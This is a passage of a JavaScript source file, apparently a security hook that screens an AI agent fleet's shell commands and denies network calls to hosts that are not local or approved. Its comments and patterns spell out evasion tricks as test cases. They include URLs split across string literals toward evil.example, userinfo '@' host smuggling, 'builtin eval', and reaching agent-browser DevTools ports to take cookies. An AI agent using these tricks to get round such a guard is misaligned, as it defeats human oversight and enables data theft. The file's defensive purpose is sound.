        id.lastIndex = i
        const nm = id.exec(codeP)
        if (!nm || !argEndsAt(codeP, i + nm[0].length, close)) return null
        uses.push({ name: nm[0], at: i })
        covered.push([m.index, m.index + m[0].length])
        continue
      }
    } else {
      lit = plainLiteralAt(codeP, text, i, true)
    }
    if (!lit || !argEndsAt(codeP, lit.end, close)) return null
    const a = literalAuthority(lit.content)
    if (!a) return null
    dests.push(a)
    covered.push([m.index, m.index + m[0].length])
  }
  // urlopen(<name>): the name must be assigned exactly once, straight from a literal Request, and appear
  // nowhere else but as an urlopen argument or in add_header (full_url / host / set_proxy are forbidden above).
  for (const name of new Set(uses.map((u) => u.name))) {
    const okAt = new Set(uses.filter((u) => u.name === name).map((u) => u.at))
    const assigns = [...codeP.matchAll(new RegExp(`(?:^|;)[ \\t]*(${name})[ \\t]*=(?!=)[ \\t]*(?:urllib\\.request\\.)?Request[ \\t]*\\(`, 'dgm'))]
    if (assigns.length !== 1) return null
    const ac = closeParen(codeP, assigns[0].index + assigns[0][0].length - 1)
    if (ac === -1 || !/^[ \t]*(?:\r?\n|;|$)/.test(codeP.slice(ac + 1))) return null
    okAt.add(assigns[0].indices[1][0])
    for (const h of codeP.matchAll(new RegExp(`(?<![\\w.])${name}\\.(?:add_header|add_unredirected_header)[ \\t]*\\(`, 'g'))) okAt.add(h.index)
    for (const o of code.matchAll(new RegExp(`(?<!\\w)${name}(?!\\w)`, 'g'))) if (!okAt.has(o.index)) return null
  }
  if (dests.length === 0) return null
  // Nothing network-ish may be left once the accepted calls, the imports and the urllib.parse / .error
  // helpers are taken out.
  const imports = []
  for (const m of code.matchAll(/(^|[\n;])([ \t]*(?:import|from)\b[^\n;]*)/g)) imports.push([m.index + m[1].length, m.index + m[0].length])
  const helpers = [...code.matchAll(/(?<![\w.])urllib\.(?:parse|error)\.[A-Za-z_]\w*/g)].map((m) => [m.index, m.index + m[0].length])
  const rest = blankSpans(code, [...imports, ...covered, ...helpers])
  if (/\b(?:urllib|requests|urlopen|Request)\b/.test(rest) || NET_PRIMITIVE.test(rest)) return null
  if (new Set(dests.map((d) => d.authority)).size > 1) return null
  return [...new Set(dests.map((d) => d.host))]
}
// Proxy evidence in a Python program that uses the network, or null: a proxy handler / argument / session
// attribute, or the environment touched next to a *_proxy name. Read on the code, or on the whole text
// when the scan cannot read the program (stricter).
export function pythonProxyEvidence(source) {
  const text = source.normalize('NFKC')
  const code = pythonCodeOnly(text) ?? text
  let m = /\b(?:ProxyHandler|ProxyBasicAuthHandler|ProxyDigestAuthHandler|set_proxy|proxies|trust_env)\b/.exec(code)
  if (m) return m[0]
  if (/\b(?:environ\w*|putenv|unsetenv)\b/.test(code) && (m = /\b(?!no_proxy\b)[A-Za-z0-9]+_proxy\b/i.exec(text))) return m[0]
  return null
}

// --- node: the same idea for `fetch("<url>", ...)` -----------------------------------------------------
// The program with string bodies, template text and comments blanked (offsets kept; a `${...}` expression
// stays code), or null when it cannot be read with certainty: a `/` that is not a comment (division or a
// regex literal, told apart only by a real parser), an unterminated string or template, odd nesting.
export function jsCodeOnly(text) {
  const n = text.length
  const out = text.split('')
  let i = 0
  const blank = (a, b) => { for (let k = a; k < b; k++) if (out[k] !== '\n') out[k] = ' ' }
  const scanTemplate = (depth) => {
    if (depth > 6) return false
    i++
    let seg = i
    while (i < n) {
      const c = text[i]
      if (c === '\\') { i += 2; continue }
      if (c === '`') { blank(seg, i); i++; return true }
      if (c === '$' && text[i + 1] === '{') {
        blank(seg, i + 2); i += 2
        if (!scanCode(depth, true)) return false
        out[i] = ' '; i++; seg = i
        continue
      }
      i++
    }
    return false
  }
  const scanCode = (depth, inExpr) => {
    let braces = 0
    while (i < n) {
      const c = text[i]
      if (c === '/') {
        const d = text[i + 1]
        if (d === '/') { const e = text.indexOf('\n', i); const end = e === -1 ? n : e; blank(i, end); i = end; continue }
        if (d === '*') { const e = text.indexOf('*/', i + 2); if (e === -1) return false; blank(i, e + 2); i = e + 2; continue }
        return false
      }
      if (c === "'" || c === '"') {
        let j = i + 1
        while (j < n && text[j] !== c) { if (text[j] === '\\') j += 2; else if (text[j] === '\n') return false; else j++ }
        if (j >= n) return false
        blank(i + 1, j); i = j + 1; continue
      }
      if (c === '`') { if (!scanTemplate(depth + 1)) return false; continue }
      if (c === '{') braces++
      else if (c === '}') { if (braces === 0) return inExpr; braces-- }
      i++
    }
    return !inExpr
  }
  return scanCode(0, false) ? out.join('') : null
}
const NODE_FORBIDDEN = /\b(?:eval|Function|constructor|prototype|__proto__|globalThis|global|window|self|this|Reflect|Proxy|process|env|child_process|exec\w*|spawn\w*|fork|Worker|WebSocket|EventSource|XMLHttpRequest|sendBeacon|navigator|Deno|Bun|\w*Agent\w*|https?|http2|net|tls|dgram|dns|undici|axios|got|superagent|needle|vm|importScripts|WebAssembly|Atomics)\b/
// Destinations of a node program whose every network call is `fetch("<url>", ...)`, or null (see above).
export function nodeLiteralDestinations(source) {
  if (PY_ODD_CHARS.test(source)) return null
  const code = jsCodeOnly(source)
  if (code === null || code.length !== source.length) return null
  if (/\bimport\b/.test(code) || /\[\s*['"`]/.test(code) || /proxy|proxies|dispatcher/i.test(source)) return null
  // process.exit / .exitCode / .argv / .stdout / .stderr are harmless; any other `process` reaches the environment.
  if (NODE_FORBIDDEN.test(blankSpans(code, [...code.matchAll(/\bprocess\.(?:exit|exitCode|argv|stdout|stderr)\b/g)].map((m) => [m.index, m.index + m[0].length])))) return null
  for (const m of code.matchAll(/\brequire\b/g)) {
    const re = /require\s*\(\s*(['"])(?:node:)?(?:fs|path)\1\s*\)/y
    re.lastIndex = m.index
    if (!re.test(source)) return null
  }
  const covered = []
  const dests = []
  for (const m of code.matchAll(/(?<![\w$.])fetch\s*\(/g)) {
    const open = m.index + m[0].length - 1
    const close = closeParen(code, open)
    if (close === -1) return null
    const lit = plainLiteralAt(code, source, skipBlank(code, open + 1), false)
    if (!lit || !argEndsAt(code, lit.end, close)) return null
    const a = literalAuthority(lit.content)
    if (!a) return null
    dests.push(a)
    covered.push([m.index, m.index + m[0].length])
  }
  if (dests.length === 0) return null
  const rest = blankSpans(code, covered)
  if (/\bfetch\b/.test(rest) || NET_PRIMITIVE.test(rest)) return null
  if (new Set(dests.map((d) => d.authority)).size > 1) return null
  return [...new Set(dests.map((d) => d.host))]
}
export function nodeProxyEvidence(source) {
  const code = jsCodeOnly(source) ?? source
  let m = /\b(?:ProxyAgent|EnvHttpProxyAgent|setGlobalDispatcher)\b/.exec(code)
  if (m) return m[0]
  if (/\benv\b/.test(code) && (m = /\b(?!no_proxy\b)[A-Za-z0-9]+_proxy\b/i.exec(source))) return m[0]
  return null
}
const STDIN_PROGRAM_FLAGS = { python: new Set(['-', '-u', '-B', '-E', '-s', '-S', '-q', '-I', '-O', '-OO']), node: new Set(['-', '--no-warnings']) }
// Environment that changes which code or which certificates an interpreter loads.
const RELAX_ENV = /(?:^|[\s;&|(!{])(?:PYTHON(?!UNBUFFERED=|IOENCODING=|DONTWRITEBYTECODE=)\w*|NODE_\w*|LD_\w*|DYLD_\w*|SSL_\w*|REQUESTS_\w*|CURL_\w*|PATH)=/
const interpreterLang = (cmd) => { const c = String(cmd).toLowerCase(); return PYTHON.test(c) ? 'python' : /^node(?:js)?$/.test(c) ? 'node' : null }
// Is the heredoc / here-string at offset `at` THE PROGRAM of its interpreter? `python3 script.py <<EOF` and
// `python3 -m mod <<EOF` feed it as data to a program the hook cannot see, so only a bare `-` or a few
// harmless flags, exactly one stdin feed, and at most output redirections qualify.
function programFedOnStdin(orig, masked, at, env, lang, here, feedText) {
  for (const [a, b] of spans(masked)) {
    if (at < a || at > b) continue
    const uw = shellWords(expand(orig.slice(a, b), env))
    const ci = commandIndex(uw)
    if (ci >= uw.length) return false
    const rest = uw.slice(ci + 1)
    let feeds = 0
    for (let k = 0; k < rest.length; k++) {
      const w = rest[k]
      if (STDIN_PROGRAM_FLAGS[lang].has(w)) continue
      if (/^<<<?-?$/.test(w)) { feeds++; k++; continue }
      if (/^<<<?-?\S/.test(w)) { feeds++; continue }
      if (/^\d*>>?(?:&\d+|[^<>&\s]+)$/.test(w) || /^&>>?[^<>&\s]+$/.test(w)) continue
      if (/^\d*>>?$/.test(w)) { k++; continue }
      // The lifted here-string operator is gone from the text: its word (the program) is the one left over.
      if (here) { feeds++; continue }
      return false
    }
    // A here-string's word must be the feed itself, not some other leftover argument.
    if (here && rest[rest.length - 1] !== feedText) return false
    return feeds === 1
  }
  return false
}
// Every literal call target in `text` is local or a vendor host (and there is exactly one destination).
function literalTargetsAllowed(lang, text, vendorHosts, vendorDomains) {
  // CDPSUTI1126 (P2): a literal local target on an agent-browser DevTools port is no relaxation: the program is
  // judged by every destination in it (codeDestinations)
  if (codeNamesAgentBrowserPort(text)) return false
  const hosts = lang === 'python' ? pythonLiteralDestinations(text) : nodeLiteralDestinations(text)
  return hosts !== null && hosts.length > 0 && hosts.every((h) => isLocalHost(h) || vendorHosts.has(h) || hostInDomains(h, vendorDomains))
}
// The verdict for one Python / node program fed on stdin that uses the network: { proxy, literalOnly }.
// `proxy` is the evidence of a proxy (command, enclosing level or code), which denies; `literalOnly` is true
// when the program may be judged by its literal call targets alone. An internal error in this section reads as
// "cannot tell": a proxy marker (deny) or no relaxation (the old rule), never a fail-open of the hook.
function stdinProgramVerdict(lang, text, f, orig, masked, env, vendorHosts, vendorDomains) {
  let proxy
  try {
    proxy = sessionEnvProxy ?? envRedirect(masked) ?? (lang === 'python' ? pythonProxyEvidence(text) : nodeProxyEvidence(text))
  } catch {
    proxy = '<proxy check failed>'
  }
  if (proxy) return { proxy, literalOnly: false }
  try {
    const literalOnly = !((f.expands || f.here) && /[$`\\]/.test(text))
      && !sessionLoadEnv && envIndirect(orig, masked) === null
      && programFedOnStdin(orig, masked, f.at, env, lang, f.here === true, f.text)
      && literalTargetsAllowed(lang, text, vendorHosts, vendorDomains)
    return { proxy: null, literalOnly }
  } catch (error) {
    if (error instanceof AmbiguousShellSyntax) throw error
    return { proxy: null, literalOnly: false }
  }
}

// Words that can stand before the real command word of a sub-command. The shell keywords are here
// because `for p in a b; do curl ...` splits at `;` into a span that starts with `do`, and without
// them a curl inside a loop or an if/then body was never looked at.
export const PREFIX_WORDS = new Set(['env', 'sudo', 'command', 'exec', 'time', 'nohup', 'nice',
  'timeout', 'stdbuf', 'do', 'then', 'else', 'elif', '{', '(', '!', 'if', 'while', 'until', 'setsid', 'busybox', 'toybox',
  // `builtin NAME` runs the shell builtin NAME: `builtin eval '...'` is eval (#1931 review 6).
  'builtin'])
// A prefix COMMAND (not a keyword) may carry its own options before the real command word:
// `timeout -k 5 30 cmd`, `stdbuf -oL cmd`, `nice -n 5 cmd`, `env -u X A=1 cmd`, `sudo -u u cmd`.
// Every word starting with `-` is skipped; the options listed here also consume the next word.
// `timeout` additionally takes one positional DURATION. A missing entry here errs toward reading an
// option VALUE as the command word, which only hides a command; the per-prefix test catches that.
const PREFIX_OPT_VALUE = {
  env: new Set(['-u', '--unset', '-C', '--chdir', '-S', '--split-string']),
  sudo: new Set(['-u', '--user', '-g', '--group', '-h', '--host', '-p', '--prompt', '-C', '--close-from',
    '-D', '--chdir', '-r', '--role', '-t', '--type', '-U', '--other-user', '-T', '--command-timeout']),
  exec: new Set(['-a']),
  nice: new Set(['-n', '--adjustment']),
  timeout: new Set(['-s', '--signal', '-k', '--kill-after']),
  stdbuf: new Set(['-o', '--output', '-e', '--error', '-i', '--input']),
}
// `builtin` is here for its `--`: `builtin -- eval '...'` is eval as well (#1931 review 7).
const PREFIX_COMMANDS = new Set(['env', 'sudo', 'command', 'exec', 'time', 'nohup', 'nice', 'timeout', 'stdbuf', 'setsid', 'builtin'])
const PREFIX_POSITIONALS = { timeout: 1 }
const REDIR_WORD = /^\d*(?:<>|<<<|<<-?|<|>\||>>?|&>>?)&?/
// The assignments bash takes before a command word: `a=1`, `a+=1`, `a[0]=1`, `a[i]+=1`. A subscript with blanks
// (`a[1 + 1]=1`) is several words here; commandIndex runs on to the one that closes it.
const ASSIGNMENT = /^[A-Za-z_]\w*(?:\[.*\])?\+?=/s
// `coproc NAME` takes a name only before a compound command; before a simple one the next word is the command.
const COMPOUND_START = /^(?:\(|(?:\{|\[\[|if|while|until|for|case|select)$)/
// Index of the real command word in `mw` (a sub-command's words): assignments, prefix words and
// the prefix commands' own options and arguments are skipped.
export function commandIndex(mw) {
  let i = 0
  while (i < mw.length) {
    // `a=( x y )`: a compound array assignment runs nothing, up to the word that closes it.
    if (/^[A-Za-z_]\w*(?:\[.*\])?\+?=\(/s.test(mw[i]) && !/\)$/.test(mw[i])) {
      while (i < mw.length && !/\)$/.test(mw[i])) i++
      i++; continue
    }
    if (ASSIGNMENT.test(mw[i])) { i++; continue }
    // `X[1 + 2]=1`: the subscript is open at the end of the word; `cur[l]` is a glob, and the shell runs what it names
    if (/^[A-Za-z_]\w*\[[^\]]*$/.test(mw[i])) {
      let j = i + 1
      while (j < mw.length && !/\]\+?=/.test(mw[j])) j++
      if (j < mw.length) { i = j + 1; continue }
    }
    if (mw[i] === 'coproc') { i += COMPOUND_START.test(mw[i + 2] ?? '') ? 2 : 1; continue }
    // A redirection may stand before the command word: `<&3 bash`, `2>/dev/null curl ...` (#1931 review 8).
    const redir = REDIR_WORD.exec(mw[i])
    if (redir) { i += redir[0] === mw[i] ? 2 : 1; continue }
    const p = mw[i].split('/').pop()
    if (!PREFIX_WORDS.has(p)) break
    i++
    if (!PREFIX_COMMANDS.has(p)) continue
    const withValue = PREFIX_OPT_VALUE[p] ?? new Set()
    let positional = PREFIX_POSITIONALS[p] ?? 0
    while (i < mw.length) {
      const a = mw[i]
      if (a === '--') { i++; break }
      if (a.startsWith('-') && a.length > 1) { i += withValue.has(a) ? 2 : 1; continue }
      if (positional > 0 && !/^[A-Za-z_][A-Za-z0-9_]*=/.test(a)) { positional--; i++; continue }
      break
    }
  }
  return i
}
// A one-liner is a DOWNLOADER only when its code uses a network primitive of the language itself.
// Measured on 7 days of fleet commands: a one-liner that merely CARRIES a URL as data (an
// inter-agent message built with subprocess + curl to localhost) must not be denied -- that was 4 of
// 10 would-be blocks. Browser automation (chromium / playwright / puppeteer) is deliberately NOT in
// this list: it is the fleet's mandated browser-verify path on its own domains, and an own-domain
// allowlist is direction (b). Stated as open, measured, and left to the owner.
// CDPSUTI1126 (P2): WebSocket / websocket(s). are network primitives (a DevTools port is reached by one)
const NET_PRIMITIVE =/\b(?:urllib|requests\.|http\.client|httplib|httpx|aiohttp|urlopen|socket\.|fetch\s*\(|https?\.(?:get|request)\s*\(|axios|node-fetch|undici|got\s*\(|LWP::|HTTP::Tiny|Net::HTTP|open-uri|IO::Socket|file_get_contents|curl_exec|Invoke-WebRequest|WebSocket|websockets?\.)|-M(?:LWP|HTTP::Tiny|IO::Socket|Net::HTTP)|['"`](?:node:)?https?['"`]\s*\)\s*\.(?:get|request)\s*\(/

export function hostOf(url) {
  const m = /^[a-z][a-z0-9+.-]*:\/\/(?:[^@/?#]*@)?(\[[^\]]*\]|[^/:?#]*)/i.exec(url)
  return m ? m[1].toLowerCase() : null
}
// Canonical dotted-quad only: no leading zero, no hex/octal/decimal/short forms.
const OCTET = '(?:25[0-5]|2[0-4]\\d|1\\d\\d|[1-9]?\\d)'
const CANON_IPV4 = new RegExp(`^${OCTET}(?:\\.${OCTET}){3}$`)
const MDNS_NAME = /^(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+local$/
// A private-network target by its literal spelling (see the PRIVATE NETWORK note in the header).
export function isPrivateTarget(host) {
  const h = String(host ?? '').toLowerCase()
  if (CANON_IPV4.test(h)) {
    const [a, b] = h.split('.').map(Number)
    return a === 10 || a === 127 || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168)
  }
  const v6 = /^\[([0-9a-f:.]+)\]$/.exec(h)
  if (v6) return /^f[cd][0-9a-f]{0,2}:/.test(v6[1]) || /^fe[89ab][0-9a-f]?:/.test(v6[1])
  return MDNS_NAME.test(h)
}
export function isLocalHost(host) { return LOCAL_HOSTS.has(host) || isPrivateTarget(host) }
// CDPSUTI1126 (P2): the agent browsers' DevTools ports (src/web/agent-browser.ts PORT_FIRST..PORT_LAST). Their CDP
// endpoint hands every cookie of the logged-in profile, HttpOnly included, to any local process that connects, so a
// LOOPBACK host on one of these ports is not local here. Decided by the literal port, like the host: a port held in a
// variable stays unread (http://localhost:$PORT is the dashboard's form). A text fence: a script file is not read.
const AGENT_BROWSER_PORT_FIRST = 9400
const AGENT_BROWSER_PORT_LAST = 9499
function isLoopback(host) { return LOCAL_HOSTS.has(host) || (CANON_IPV4.test(host) && host.startsWith('127.')) }
// CDPSUTI1126 (P2b): a port a command computes (`$(...)`, a backtick, or a variable assigned from one) reaches this
// point as liftSubstitutions' `$$...` placeholder. Only the ports file knows an agent browser's port, so a loopback
// host on a computed port counts as one; a plain variable ($PORT, the dashboard's form) stays unread.
function isAgentBrowserPort(port) {
  const p = String(port ?? '')
  if (/^\$\$+$/.test(p)) return true
  return /^\d+$/.test(p) && Number(p) >= AGENT_BROWSER_PORT_FIRST && Number(p) <= AGENT_BROWSER_PORT_LAST
}
// A loopback host on an agent-browser port is returned as host:port, which no local / private / vendor rule matches.
function agentBrowserDest(host, port) { return isLoopback(host) && isAgentBrowserPort(port) ? `${host}:${port}` : host }
// CDPSUTI1126 (P2b): a command line that reads the agent-browser ports file and names a loopback host.
function readsAgentBrowserPorts(text) {
  return /\bports\.json\b/.test(text) && /agent-browser/.test(text) && LOOPBACK_NAME.test(text)
}
const AGENT_BROWSER_PORTS_FILE = { deny: true, reason: 'agent-browser-ports-file', hosts: ['<agent-browser ports.json>'] }
const LOOPBACK_NAME = /\blocalhost\b|\b127(?:\.\d{1,3}){3}\b|\[::1\]/i
const AUTHORITY_PORT = /^(?:[^@/?#]*@)?(?:\[[^\]]*\]|[^/:?#]*):(\d+|\$\$+(?![A-Za-z0-9_{]))/
// CDPSUTI1126 (P2): does interpreter code name a loopback host on an agent-browser port (`'http://localhost:9471/x'`)?
const CODE_LOOPBACK_PORT = /:\/\/(?:[^@\s/?#'"`\\<>()]*@)?(\[[0-9A-Fa-f:.]+\]|[A-Za-z0-9.-]+):(\d+|\$\$+(?![A-Za-z0-9_{]))/g
function codeNamesAgentBrowserPort(text) {
  for (const m of String(text).matchAll(CODE_LOOPBACK_PORT)) if (agentBrowserDest(m[1].toLowerCase(), m[2]) !== m[1].toLowerCase()) return true
  return false
}
export function isExternal(url) {
  const h = hostOf(url)
  if (h === null || h === '') return false
  // CDPSUTI1126 (P2): a loopback host on an agent-browser port is a destination
  const port = AUTHORITY_PORT.exec(String(url).replace(/^[a-z][a-z0-9+.-]*:\/\//i, ''))?.[1]
  if (agentBrowserDest(h, port) !== h) return true
  return !isLocalHost(h)
}

// --- Destinations in interpreter code (card 44167c0b) -----------------------------------------------
// URL_RE stops at a quote or a backslash, so a URL built from adjacent literals (`'https://api.github.com'
// '.evil.example'`, `"https://ev"'il.example'`, `'ht'+'tps://x'`) showed no URL, or only a vendor / local
// PREFIX, and passed. The invariant: network-using interpreter code passes only if every destination in it
// reads as ONE complete literal host, and that host is local or vendor. What cannot be read as a complete
// host is an OPEN host and denies, however it was built. Used at both interpreter call sites (one-liner
// body, heredoc / here-string feed); the curl / wget argv path does not come here.
const SCHEME_SPLIT = /(?<![A-Za-z0-9_])(?:https?|ftps?|sftp|scp|tftp|smbs?|dict|gophers?|imaps?|pop3s?|smtps?|ldaps?|telnet|mqtt|rtsp|h?t{1,2}ps?):\/?['"`\\$]/i
// A scheme in a literal of its own followed, a few glue characters later (` + `, `, `, `.concat(`), by a lone
// `':'` or `':/'` literal: `'http'+':'+'//evil.example'`, `'https' ':/' '/evil.example'`. And a literal that
// opens with `//` and a host character: the tail of a protocol-relative URL (r1, B3).
const SCHEME_PIECES = /['"`](?:https?|wss?|ftps?|h?t{1,2}ps?)['"`][\s+,.()A-Za-z]{0,24}?['"`]:\/?['"`]/i
const REL_FRAGMENT = /['"`]\/\/[A-Za-z0-9.[$%{-]/
// Optional port after the host: digits, or one `{...}` / `${...}` placeholder (f-string, template literal).
const CODE_PORT = /(?:\d+|\$?\{[^{}]*\}|)/y
const CTL = /[\t\r\n]/
// `[userinfo@]` then `[v6]` or a dotted name; sticky, started at the first character after `://`.
const CODE_AUTHORITY = /(?:[^@\s/?#'"`\\<>()]*@)?(\[[0-9A-Fa-f:.]+\]|[A-Za-z0-9.-]*)/y
// What makes a literal go on: behind a `)` another string or `+`; behind a newline also `.`, `%` or `\`.
const GROUP_CONTINUES = /^(?:[+'"`]|[A-Za-z]{1,2}['"])/
const LINE_CONTINUES = /^(?:[+'"`.%\\]|[A-Za-z]{1,2}['"])/
const FILLER_WINDOW = 4000
// Skip blanks, newlines and comments (`# ...`, `// ...`, `/* ... */`). Returns the rest, or null when the
// window ended inside the filler (unknown: the caller reads it as a continuation).
function skipFiller(s) {
  let i = 0
  for (;;) {
    while (i < s.length && /\s/.test(s[i])) i++
    if (i >= s.length) return s.length >= FILLER_WINDOW ? null : ''
    if (s[i] === '#' || (s[i] === '/' && s[i + 1] === '/')) { const e = s.indexOf('\n', i); if (e === -1) return s.length >= FILLER_WINDOW ? null : ''; i = e; continue }
    if (s[i] === '/' && s[i + 1] === '*') { const e = s.indexOf('*/', i + 2); if (e === -1) return null; i = e + 2; continue }
    return s.slice(i)
  }
}
// Does a literal that just closed (`after` = the text right behind its closing quote) END there? After
// optional blanks the next character must be `) , ; ] }`, a newline, or the end of the text. A newline is a
// real end only if the next line does not go on with a string, `+`, `.` or `%` (Python joins adjacent
// strings across lines inside parentheses; JS carries on with a leading `+` or `.`). A `)` is an end unless
// it only groups the literal: `('https://api.github.com') + '.evil.example'`.
// `shellRaw` is the raw reading of a one-liner: its text still carries the SHELL's quotes, so a quote behind
// `)` may be the shell's closing quote (`node -e "fetch('https://api.github.com')"`), not a string
// continuation. There the `)` is an end; the shell-joined reading (quotes removed) decides the grouping
// case (card 44167c0b r1, B4).
function literalEnds(after, shellRaw = false) {
  const rest = after.slice(0, FILLER_WINDOW).replace(/^[ \t]+/, '')
  if (rest === '') return after.length < FILLER_WINDOW
  const n = rest[0]
  if (n === ',' || n === ';' || n === ']' || n === '}') return true
  if (n === ')') {
    if (shellRaw) return true
    const nx = skipFiller(rest.slice(1))
    return nx !== null && !GROUP_CONTINUES.test(nx)
  }
  if (n === '\n' || n === '\r') { const nx = skipFiller(rest); return nx !== null && !LINE_CONTINUES.test(nx) }
  return false
}
const printable = (s) => s.replace(/[\x00-\x1f\x7f]/g, '?')
// Is the authority that ends at `p` (host, or host and port) complete? Closed by `/ ? #`, a plain space, `)`,
// the end of the text, or a closing quote after which the literal ends. WHATWG URL parsing deletes TAB, CR
// and LF from anywhere in the input, so those never close a host: `https://api.github.com<LF>.evil.example`
// is the host api.github.com.evil.example (r1, B2).
function authorityCloses(text, p, shellRaw, afterPort) {
  const q = p < text.length ? skipCtl(text, p) : p
  if (q > p && /[A-Za-z0-9.@%_~\\-]/.test(text[q] ?? '')) return false
  const c = text[q]
  if (c === undefined || /[/?# )]/.test(c)) return true
  if (c === "'" || c === '"' || c === '`') {
    const after = text.slice(q + 1, q + 1 + FILLER_WINDOW)
    return literalEnds(after, shellRaw) || (afterPort && portLiteralContinues(after))
  }
  return false
}
// A literal that closes right behind a PORT (`'http://localhost:3420'`, `f'http://localhost:{p}'`) and goes
// on: harmless only if the next piece is a path literal (starts with `/ ? #`: `+ '/api/x'`) or an operand
// that is not a literal (`+ path`: building a URL from a variable is a post-hoc concatenation this scan
// does not follow). A literal starting with anything else (`'@evil.example'`, `'.evil'`, `'pass@..'`)
// extends the authority, and so does `.concat(...)`, `% (...)`, `\` (r1, B1).
function portLiteralContinues(after) {
  let s = after
  for (;;) {
    const nx = skipFiller(s)
    if (nx === null) return false
    s = nx
    if (s[0] === ')') { s = s.slice(1); continue }
    break
  }
  if (s[0] === '+') {
    const nx = skipFiller(s.slice(1))
    if (nx === null || nx === '') return false
    s = nx
    const lit = /^[rRbBuUfF]{0,2}['"`](.?)/.exec(s)
    return lit ? lit[1] !== '' && '/?#'.includes(lit[1]) : true
  }
  const lit = /^[rRbBuUfF]{0,2}['"`](.?)/.exec(s)
  return lit ? lit[1] !== '' && '/?#'.includes(lit[1]) : false
}
function skipCtl(text, i) {
  while (i < text.length && CTL.test(text[i])) i++
  return i
}
function scanCode(text, closed, open, shellRaw = false) {
  for (let from = text.indexOf('://'); from !== -1; from = text.indexOf('://', from)) {
    const at = from + 3
    from = at
    const bare = !/[A-Za-z0-9+.-]/.test(text[at - 4] ?? '')   // no scheme-like character before `://`
    CODE_AUTHORITY.lastIndex = at
    const a = CODE_AUTHORITY.exec(text)
    const host = a[1]
    const end = at + a[0].length
    let c = text[end]
    // A port is part of the authority: after `:` read digits or one placeholder, then the SAME closing rule
    // as after the host. Anything else behind it (`+`, another literal, `@`, `:`, letters) is an open host:
    // `'http://localhost:3420' + '@evil.example'` reaches evil.example (r1, B1).
    let p = end
    let afterPort = false
    const q = skipCtl(text, end)
    if (text[q] === ':') {
      CODE_PORT.lastIndex = q + 1
      p = q + 1 + CODE_PORT.exec(text)[0].length
      c = text[p]
      afterPort = true
    }
    // CDPSUTI1126 (P2): a loopback host on an agent-browser port (a literal one, or a computed `$$...` placeholder)
    // is a destination, whatever follows it; it joins the closed hosts, which deny
    if (afterPort && host !== '') {
      const port = /^(?:\d+|\$\$+(?![A-Za-z0-9_{]))/.exec(text.slice(q + 1, q + 1 + 40))?.[0]
      const dest = agentBrowserDest(host.toLowerCase(), port)
      if (dest !== host.toLowerCase()) { closed.push(dest); continue }
    }
    const ok = authorityCloses(text, p, shellRaw, afterPort)
    if (host === '') {
      if (c === '/') continue                 // `file:///x`: an empty host followed by `/` names no network destination
      if (bare && ok) continue                // a lone `'://'` (split, replace): nothing is named
    } else if (ok) {
      const h = host.toLowerCase()
      if (!isLocalHost(h)) closed.push(h)
      continue
    }
    open.push(`<open host: ${printable(host + (c ?? '')).slice(0, 40)}>`)
  }
  if (SCHEME_SPLIT.test(text) || SCHEME_PIECES.test(text) || REL_FRAGMENT.test(text)) open.push('<split scheme>')
}
// The destinations of interpreter code: the external hosts that are CLOSED (read as a whole), then the
// markers for what is not. `shellJoin` adds the reading bash gives a one-liner (quotes removed, adjacent
// pieces joined: shellWords); a heredoc / here-string body is not shell-joined, its quotes are literal. The
// union of the readings only adds findings. shellWords may throw AmbiguousShellSyntax; it is NOT caught
// here, classify() denies on it. A `<...>` marker is never a vendor host, so the caller's filter keeps it.
export function codeDestinations(text, { shellJoin = false } = {}) {
  const closed = []
  const open = []
  scanCode(text, closed, open, shellJoin)
  if (shellJoin) scanCode(shellWords(text).join(' '), closed, open)
  return [...new Set(closed), ...new Set(open)]
}
// Python and JavaScript join a string literal's backslash-newline themselves (the pair vanishes), so a host
// split by one (`"http://localhost\<LF>.evil.example/"`) is the host localhost.evil.example for the
// interpreter, while the raw reading above sees a closed `localhost` or an open host by accident. When the
// code holds an odd backslash run right before a LF, it is also read with those pairs removed (an even run
// is escaped backslashes and joins nothing); the union of the findings decides, so the raw reading's hosts
// all stay. Without such a pair this is exactly the single call (card 0983a3fc, N3).
const ODD_BACKSLASH_LF = /(?<!\\)(?:\\\\)*\\\n/
const ODD_BACKSLASH_LF_G = /(?<!\\)((?:\\\\)*)\\\n/g
function interpreterDestinations(text, opts) {
  const found = codeDestinations(text, opts)
  if (!ODD_BACKSLASH_LF.test(text)) return found
  const joined = text.replace(ODD_BACKSLASH_LF_G, '$1')
  return [...new Set([...found, ...codeDestinations(joined, opts)])]
}
function spans(masked) {
  const out = []; let start = 0
  // A lone `&` ends a command like `;` (`bash <&3 & wait`, #1931 review 8); `&` of a redirection
  // (`2>&1`, `<&3`, `&>f`) does not. `|&` splits at both characters: a pipe, then an empty span.
  // The `|` of `>|` (write over noclobber) is a redirection, not a pipe (#1931 review 9).
  const re = /&&|\|\||;|(?<!>)\||\n|(?<![<>])&(?!>)/g; let m
  while ((m = re.exec(masked))) {
    // A backslash-escaped separator (`u\;u.urlopen(...)`, `a\&b`) is a literal character of the word, not
    // the end of the command (card 44167c0b, B07): splitting there cut an interpreter body in two.
    // A newline is the exception (card 0983a3fc, N1): every backslash-newline the shell joins is already gone
    // from the text (joinShellLines), so one that is left is no continuation (a comment's end, a blanked
    // literal, backslash + CR + LF) and the command ends there.
    let bs = 0
    while (m.index - bs > 0 && masked[m.index - bs - 1] === '\\') bs++
    if (bs % 2 === 1 && m[0] !== '\n') { re.lastIndex = m.index + 1; continue }
    out.push([start, m.index]); start = m.index + m[0].length
  }
  out.push([start, masked.length])
  return out
}
function words(s) { return s.trim().split(/\s+/).filter(Boolean) }
function collectAssignments(orig, masked) {
  const env = {}
  for (const [a, b] of spans(masked)) {
    const seg = orig.slice(a, b)
    for (const m of seg.matchAll(/(?:^|\s)(?:export\s+|local\s+|readonly\s+)?([A-Za-z_][A-Za-z0-9_]*)=("([^"]*)"|'([^']*)'|([^\s]*))/g)) {
      env[m[1]] = m[3] ?? m[4] ?? m[5] ?? ''
    }
  }
  return env
}
// `for NAME in w1 w2 ...`: the loop variable takes EACH value in turn.
// NAME=value alone never saw it, so `for u in https://x ...; do curl "$u"; done` reached curl with an
// unread destination and passed, while the same URL as a literal or a plain assignment was denied.
// The keyword is found in the MASKED text (a quoted "for u in" is not a loop), the values are read
// from the ORIGINAL text, unquoted, with this command's assignments expanded in them.
function collectLoops(orig, masked, env) {
  const loops = {}
  for (const [a, b] of spans(masked)) {
